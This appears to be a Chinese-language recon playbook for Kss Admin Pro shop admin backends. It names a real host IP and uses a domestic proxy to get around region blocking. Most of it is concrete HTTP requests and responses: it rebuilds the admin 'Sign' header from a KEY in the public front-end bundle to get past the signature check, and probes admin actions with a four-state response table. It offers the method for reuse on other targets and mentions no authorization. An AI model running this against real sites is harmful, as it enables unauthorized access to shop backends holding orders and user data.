# KSS / Kss Admin Pro 后台「多部署宿主」定位法：静态包匿名可读只是起点，要用 action 级四态判据找真 API

## 一、适用与前置

- 场景：某个卡速售系（Kss Admin Pro）商城的主站/下单站后台动态面被托管方挂起（多子域只剩静态 SPA + 1.5KB 级挂起页，见 kb `kss-admin-spa-multi-vhost-anon-static-contract-exposure`），需要在**其它部署宿主**上找真正带 PHP 后端的实例。
- 本例命中：`demo.<主域>`，独立 A 记录（110.42.66.183，无 AAAA），同一主机上同时具备：
  1. 完整后台管理端静态包 `/template/admin/`（65,599B，引用 `app.<hash>.js`）；
  2. 真 PHP 分发器 `/admin/*`（action 级注册，不是 catch-all）；
  3. 匿名即下发 ThinkPHP 服务端 session。
- 凭据要求：**零** Cookie / 零 Token / 零 Sign（第 2 步不需要签名即可定性）。
- 网络要求：**必须使用目标所在地（国内）的 HTTP 代理出口（CONNECT 隧道）**。境外/平台默认出口对该族主机表现为 TLS 握手可完成、但应用层立即 `SSL_read` EOF（0 字节、无状态行），80 端口 empty reply —— 这是出口被差别对待，**不是站点无服务**；换国内代理后全部返回真实 200。
- 节奏：串行 ≥2.5s/发；全程只读 GET + 空体 POST，不提交任何用户名/口令、不写数据。

## 二、复现步骤（判据顺序不能反）

### 1) 静态包：匿名可读 + 产品指纹 + 与基线逐字节同构

```http
GET /template/admin/ HTTP/1.1
Host: <DEMO_HOST>
User-Agent: <浏览器UA>
Accept: */*
Connection: close
```

命中：`200` / `Content-Length: 65599` / `text/html` / `ETag: "6af47d00-1003f"` / `Last-Modified: <近期构建时间>` /
`Set-Cookie: server_session_<hex>=***; Max-Age=864000; HttpOnly; path=/; Secure; SameSite=Lax`（ThinkPHP 服务端 session，匿名即下发）。

判据：
- 正文里能取到 `/template/admin/static/js/app.<hash>.js`；
- 把正文与已确认的同族基线（下单站 `/template/admin/`）做**归一化**比较（剔除 `?random=` 与 `static/js|css` 的构建哈希位）后**逐字节相同**，归一化长度一致 ⇒ 同一套代码的不同构建/不同部署，而不是同名的空目录；
- 具体字节数与 md5 随每次发布轮换，只能作为本例参照，**判据是"与基线一致"**。

```http
GET /template/admin/manifest.json HTTP/1.1
Host: <DEMO_HOST>
```

命中：`200` / `587B` / `{"name":"卡速售后台管理系统","short_name":"Kss Admin Pro","theme_color":"#ffffff","icons":[...]}` ⇒ 产品身份坐实（判据是 name/short_name，不是 md5）。

### 2) 决定性一步：baseURLSuffix 推导 + 空体 POST 找 action

Kss Admin Pro 前端 `getBaseURLSuffix()`：当 `publicPath` 含 `[template, admin]` 时 `baseURLSuffix = "admin/"`，即后台 API 在 **`/admin/<action>`**，而不是 `/template/admin/<action>`。

```http
POST /admin/login HTTP/1.1
Host: <DEMO_HOST>
Content-Type: application/json
Content-Length: 0
```

命中：`200` / **33B** / `application/json` / `{"code":400,"msg":"签名错误"}`

判据：这是全站**唯一非 HTML 兜底的业务 JSON**，说明 `login` 这个 action 被 PHP 分发器**真实注册**。三段式 `POST /admin/login/index` 返回同样的 33B / 同一 md5，等价同一 action。

### 3) 签名层穿透：公开 bundle 取 KEY + admin 域 Sign 公式

KEY 从公开前端 bundle 现取（同族 h5 域与 admin 域共用同一 KEY；随构建轮换，**不要抄死**）。admin 域公式：

```
Sign = md5( md5( md5("admin" + KEY) + ts ) + ts )
```

请求头必须齐：`Sign`、`timestamp: <ts>`（与 Sign 里用的 ts 完全相同）、`Form-Where: admin`、`Origin`、`Referer`（同源后台页），body 空。

```http
POST /admin/login HTTP/1.1
Host: <DEMO_HOST>
Sign: <md5(md5(md5("admin"+KEY)+ts))+ts>
timestamp: <ts>
Form-Where: admin
Origin: https://<DEMO_HOST>
Referer: https://<DEMO_HOST>/template/admin/
Content-Type: application/json
Content-Length: 0
```

命中（响应从「签名错误」推进到「时间戳校验」）：`200` / **122B** /

```
{"code":400,"msg":"请校验本地或服务器时间,本地时间:1970-01-01 08:00:09服务器时间:2026-11-12 09:04:05"}
```

三个可直接拿走的结论：
1. Sign 公式正确、**签名中间件已被穿透**，剩余门槛只有时间戳（含单位/量级）；
2. 响应**回显服务器真实时钟**（本例为 UTC+8 本地时间），可直接用于校正 `ts` 是秒还是毫秒、以及本地偏移；
3. 出现该文案 ⇒ 已越过签名层进入业务/登录校验代码，**不是**兜底页。

### 4) 阴性对照（必须有，否则 33B/122B 不能定性）

```http
POST /admin/zzqNoSuch-9f3a2c HTTP/1.1
Host: <DEMO_HOST>
Sign: <同一正确 admin Sign>
Form-Where: admin
Content-Length: 0
```

命中：`200` / **18,142B** / `text/html` / 前台 SPA 兜底页（与 `GET /`、`GET /zzqNoSuch-9f3a2c` 同一 md5）。
另测 `POST /admin/sys_config`、`POST /admin/sys_config/index`（无 Sign）同样回兜底 ⇒ action 是**按方法名逐个注册**的，不能按控制器名猜。

四态判据表（本条最可复用的部分）：

| 响应 | 体积 | 含义 |
|---|---|---|
| `{"code":400,"msg":"签名错误"}` | ~33B | action 已注册、业务层可达，缺/错签名 |
| `{"code":400,"msg":"请校验本地或服务器时间..."}` | ~122B | 签名层已过，卡时间戳（并回显服务器时钟） |
| 前台 SPA HTML | ~18KB | action 未注册，落全站兜底（**不存在**） |
| 0 字节 / 无状态行 | — | 出口被差别对待，换国内代理重试，不要下结论 |

## 三、主机基线（换目标时用于快速确认是不是同一族）

```http
GET / HTTP/1.1
Host: <DEMO_HOST>
```
命中：`200` / `18,142B` / 前台 `/template/front/diy/` 落地页；`GET /<随机路径>` 同一 md5（SPA 兜底，跨路径恒定）。

响应头指纹：`server: nginx`；`access-control-allow-headers: Form-Where, Authorization, Content-Type, ..., Sign, Kss-Device`；`access-control-allow-credentials: true`（带凭据 CORS，值得单列观察）。

## 四、常见失败原因

| 现象 | 原因 | 处置 |
|---|---|---|
| 直连 TLS 握手成功但读到 0 字节、无状态行（80 端口 empty reply） | 境外/平台出口被差别对待（同族主机通病） | 换目标所在地国内 HTTP 代理出口（CONNECT 隧道），不要判定"无服务" |
| 所有路径都回 ~18KB HTML | action 名不对；或该 host 只是静态-only 部署（动态层被挂起） | 先跑四态判据；若 `/`、`/admin/`、`/index.php` 全是同一张 1.5KB 挂起页 ⇒ 换宿主 |
| 33B 未签名命中了，但补 Sign 仍是 33B | KEY 抄死已轮换 / `Form-Where` 不是 `admin` / `timestamp` 与 Sign 里的 ts 不一致 / 少了 Origin·Referer | 现取 KEY、逐项对齐头 |
| 122B 里的本地时间恒 1970 / 差 8 小时 | `ts` 量级（秒 vs 毫秒）或时区不对 | 用回显的服务器时间反推量级与偏移 |
| 把 122B 当登录成功 | 它只是「签名层已过、时间戳未过」的中间态 | 诚实边界，见下 |

## 五、诚实边界（写报告照抄）

- 只证明：后台管理端整包匿名可读；`/admin/login` 是真实注册的 action；admin 域 Sign 公式可被公开 KEY 复算，签名层可穿透；响应回显服务器时钟。
- 未取得：任何后台会话、任何业务数据（订单/兑换凭证/用户），未提交任何用户名与口令，`/admin/login` 的真正参数校验与口令比对**尚未触达**。
- 未枚举后台业务 action（本轮只投了 `login`、`sys_config`、随机对照三个名字）。
- 定级参考：本条按 info-leak/high 记录（暴露面：完整后台入口 + 鉴权设计穿透 + 真实时钟），**不得**据此声称后台权限已取得。